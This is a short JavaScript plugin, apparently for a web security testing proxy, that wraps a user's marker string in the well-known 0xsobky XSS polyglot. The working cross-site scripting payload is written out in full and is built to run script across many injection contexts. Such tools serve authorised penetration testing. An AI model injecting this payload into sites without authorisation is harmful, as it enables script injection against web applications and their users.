/**
 * ============================================================================
 *  CONVERT WORKFLOW — XSS Polyglot Wrapper
 * ============================================================================
 *  WHAT IT DOES
 *    Wraps your selected input/marker into a battle-tested XSS polyglot — a
 *    single payload crafted to execute across MANY injection contexts (HTML
 *    body, attributes, JS strings, comments) at once. Great for a first shot
 *    when you don't yet know the exact context.
 *
 *    The famous 0xsobky/Ashar Javed polyglot is included and your marker is
 *    appended so you can spot the reflection.
 *
 *  HOW TO USE
 *    Convert workflow: Convert Start -> Javascript(this) -> Convert End.
 *    Select your marker text -> Convert -> XSS Polyglot. Paste the result into
 *    the parameter you're testing.
 *
 *  @param {BytesInput} input
 *  @param {SDK} sdk
 *  @returns {string}
 * ============================================================================
 */
export function run(input, sdk) {
  const marker = (sdk.asString(input).trim() || "cxss").replace(/[^A-Za-z0-9_]/g, "").slice(0, 16) || "cxss";

  // Ashar Javed / 0xsobky-style polyglot — executes in a wide range of contexts.
  const polyglot =
    `jaVasCript:/*-/*\`/*\\\`/*'/*"/**/(/* */oNcliCk=alert(${JSON.stringify(marker)}) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert(${JSON.stringify(marker)})//>\\x3e`;

  sdk.console.log(`XSS polyglot built with marker "${marker}". Search the response for "${marker}" and watch for alert().`);
  return polyglot;
}
